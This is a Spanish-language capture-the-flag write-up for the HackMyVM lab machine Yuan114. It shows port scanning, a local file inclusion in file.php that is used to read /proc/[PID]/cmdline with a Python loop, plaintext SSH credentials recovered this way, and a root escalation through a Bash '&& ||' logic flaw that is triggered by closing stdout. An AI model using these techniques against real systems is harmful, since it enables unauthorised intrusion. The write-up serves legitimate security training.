## Resumen ejecutivo

La máquina expone dos servicios: SSH en el puerto 22 (OpenSSH 8.4p1 sobre Debian) y un servidor web Apache 2.4.62 en el puerto 80. Al acceder al sitio web se muestra un mensaje en chino y, mediante un descubrimiento de archivos y directorios con `gobuster`, se localiza `file.php`, que responde con un código de estado 500. Fuzzeando parámetros sobre este archivo se identifica el parámetro `file`, el cual habilita una vulnerabilidad de inclusión local de archivos (LFI) que permite leer rutas internas del sistema. Aprovechando esta LFI para consultar `/proc/[PID]/cmdline`, se construye un script en Python que enumera los procesos en ejecución, descubriendo en la línea de comandos de uno de ellos las credenciales en texto claro `welcome:6WXqj9Vc2tdXQ3TN0z54`, que permiten iniciar sesión vía SSH como el usuario `welcome`. En la post-explotación, `sudo -l` revela permisos NOPASSWD sobre `/opt/read.sh` y `/opt/short.sh`; este último simula un juego que exige adivinar un número aleatorio para obtener una shell, pero contiene un fallo de lógica al encadenar los operadores `&&` y `||`, de forma que cualquier fallo en el comando `echo` deriva en la ejecución de `bash -i` sin importar si la adivinanza fue correcta. La escalada de privilegios se logra forzando ese fallo: al invocar el script con `sudo /opt/short.sh >&-`, se cierra el descriptor de salida estándar, lo que provoca que `echo` falle y se obtenga una shell como root (ajustando después los descriptores con `exec 1>&0 2>&0` para poder interactuar con la sesión). Por la sencillez de la cadena de explotación —una LFI directa, enumeración de procesos sin cifrado de credenciales y un error de lógica trivial en Bash— la máquina está catalogada con un nivel de dificultad fácil.

| Creador | Nombre de la máquina | Dificultad | Plataforma |
| --- | --- | --- | --- |
| LingMj | Yuan114 | Fácil | HackMyVM |

## Hosts discovery (descubrimiento de hosts)

```bash
❯ nmap -sn 192.168.0.0/24 | grep "Nmap scan"          
Nmap scan report for 192.168.0.1
Nmap scan report for 114 (192.168.0.122)
Nmap scan report for navi (192.168.0.131)
```

## Enumeración

```bash
# Nmap 7.99 scan initiated Tue May 19 05:05:12 2026 as: /usr/lib/nmap/nmap -p 22,80 -sCV -sS -Pn -vvv -oN nmap.txt -oX nmap.xml 192.168.0.122
Nmap scan report for 114 (192.168.0.122)
Host is up, received arp-response (0.00038s latency).
Scanned at 2026-05-19 05:05:12 -04 for 7s

PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 64 OpenSSH 8.4p1 Debian 5+deb11u3 (protocol 2.0)
| ssh-hostkey: 
|   3072 f6:a3:b6:78:c4:62:af:44:bb:1a:a0:0c:08:6b:98:f7 (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQDRmicDuAIhDTuUUa37WCIEK2z2F1aDUtiJpok20zMzkbe1B41ZvvydX3JHjf7mgl0F/HRQlGHiA23Il+dwr0YbbBa2ggd5gDl95RSHhuUff/DIC10OFbP3YU8A4ItFb8pR6dN8jr+zU1SZvfx6FWApSkTJmeLPq9PN889+ibvckJcOMqrm1Y05FW2VCWn8QRvwivnuW7iU51IVz7arFe8JShXOLu0ANNqZEXyJyWjaK+MqyOK6ZtoWdyinEQFua81+tBZuvS+qb+AG15/h5hBsS/tUgVk5SieY6cCRvkYFHB099e1ggrigfnN4Kq2GvzRUYkegjkPzJFQ7BhPyxT/kDKrlVcLX54sXrp0poU5R9SqSnnESXVM4HQfjIIjTrJFufc2nBF+4f8dH3qtQ+jJkcPEKNVSKKEDULEk1BSBdokhh1GidxQY7ok+hEb9/wPmo6RBeb1d5t11SP8R5UHyI/yucRpS2M8hpBaovJv8pX1VwpOz3tUDJWCpkB3K8HDk=
|   256 bb:e8:a2:31:d4:05:a9:c9:31:ff:62:f6:32:84:21:9d (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBI2Hl4ZEYgnoDQflo03hI6346mXex6OPxHEjxDufHbkQZVosDPFwZttA8gloBLYLtvDVo9LZZwtv7F/EIiQoIHE=
|   256 3b:ae:34:64:4f:a5:75:b9:4a:b9:81:f9:89:76:99:eb (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAILRLvZKpSJkETalR4sqzJOh8a4ivZ8wGt1HfdV3OMNY1
80/tcp open  http    syn-ack ttl 64 Apache httpd 2.4.62 ((Debian))
|_http-server-header: Apache/2.4.62 (Debian)
|_http-title: 400 Bad Request
MAC Address: 08:00:27:57:17:88 (Oracle VirtualBox virtual NIC)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Read data files from: /usr/share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Tue May 19 05:05:19 2026 -- 1 IP address (1 host up) scanned in 6.86 seconds

```

| Vector | Servicio (Puerto) | Versión             | Qué permite                          | Qué intentar        | Notas |
| ------ | ----------------- | ------------------- | ------------------------------------- | -------------------- | ----- |
| 1      | ssh (22)          | OpenSSH 8.4p1       | Acceso autenticado a la máquina      | Buscar credenciales |       |
| 2      | http (80)         | Apache httpd 2.4.62 | Gran abanico de vulnerabilidades web  |                      |       |

### HTTP

Al acceder al servicio web alojado en el puerto 80, se observa el siguiente contenido:

![](imagenes/1.png)

El mensaje en chino traducido dice lo siguiente: «Cuanta más gente conozco, más me encantan los perros».

Al realizar un descubrimiento de archivos y directorios con gobuster, se identifican los siguientes archivos:

```
index.html     [Status: 200, Size: 615, Words: 177, Lines: 27, Duration: 1ms]
file.php       [Status: 500, Size: 0, Words: 1, Lines: 1, Duration: 5ms]
```

Se identifica un archivo `file.php` con un código de estado **500**. Este error indica que el servidor encontró una condición inesperada al intentar procesar el archivo PHP, lo que le impide completar la solicitud; sin embargo, esto confirma que el archivo existe.

Luego de probar algunas opciones adicionales, se decide fuzzear parámetros en el archivo `file.php`. De esta forma se logra identificar el parámetro `file`, el cual permite leer archivos internos del sistema (Local File Inclusion).

```
file           [Status: 200, Size: 1394, Words: 13, Lines: 27, Duration: 15ms]
```

## Explotación

Después de probar varias alternativas sin éxito, se recurrió al video de [Miguel A.](https://www.youtube.com/watch?v=V7uWnP88kw4&t=205s) en YouTube, donde se resuelve esta máquina. Allí se descubrió que es posible enumerar los procesos del sistema a través de la ruta `/proc/[PID]/cmdline`, por lo que se construyó un script en Python para automatizar la enumeración de procesos:

```python
#!/usr/bin/python3
import requests

for i in range(0, 10000):
    url = f"http://192.168.0.122/file.php?file=/proc/{i}/cmdline"
    peticion = requests.get(url)
    if len(peticion.text) > 0:
        print(f"[+] PID {i} is valid")
        print(f"[+] Command line: {peticion.text}")
```

De esta forma se obtiene el siguiente resultado:

```bash
[+] PID 333 is valid
[+] Command line: service --user welcome --password 6WXqj9Vc2tdXQ3TN0z54 --host localhost --port 8080infinity
```

Con estas credenciales se logra acceder a la máquina a través de SSH:

```
welcome@114:~$ whoami ; hostname ; hostname -I
welcome
114
192.168.0.122 
```

## Post Explotación

Al ejecutar el comando `sudo -l`, se observa que el usuario tiene permisos para ejecutar los siguientes scripts como root:

```
(ALL) NOPASSWD: /opt/read.sh
(ALL) NOPASSWD: /opt/short.sh
```

El archivo crítico aquí es `/opt/short.sh`; al leerlo se observa lo siguiente:

```bash
#!/bin/bash

PATH=/usr/bin
My_guess=$RANDOM

echo "This is script logic"
cat << EOF
if [ "$1" != "$My_guess" ] ;then
    echo "Nop"; 
else
    bash -i;
fi
EOF

[ "$1" != "$My_guess" ] && echo "Nop" || bash -i
```

Este script simula un juego en el que se debe adivinar un número aleatorio (`$My_guess`) para obtener una shell (`bash -i`).

El script se vuelve **crítico** por un fallo de lógica al encadenar los operadores `&&` y `||`. En Bash, la estructura `A && B || C` no es un `if/else` real. Si el comando `B` (`echo "Nop"`) falla por cualquier motivo, el intérprete ejecutará automáticamente `C` (`bash -i`), **sin importar si la adivinanza (`A`) fue correcta o no**.

## Escalada de privilegios

Este script puede explotarse cerrando el descriptor de salida estándar del comando `echo` mediante `>&-`; esta secuencia hace que `echo` falle, lo que provoca la ejecución del comando `bash -i`:

```bash
welcome@114:~$ sudo /opt/short.sh >&-
```

Con esto se obtiene una sesión como root; sin embargo, al intentar ejecutar cualquier comando se produce un error. Para solucionarlo es necesario ejecutar `exec 1>&0 2>&0`:

```
root@114:/home/welcome# id
id: write error: Bad file descriptor
root@114:/home/welcome# exec 1>&0 2>&0
root@114:/home/welcome# id
uid=0(root) gid=0(root) groups=0(root)
```
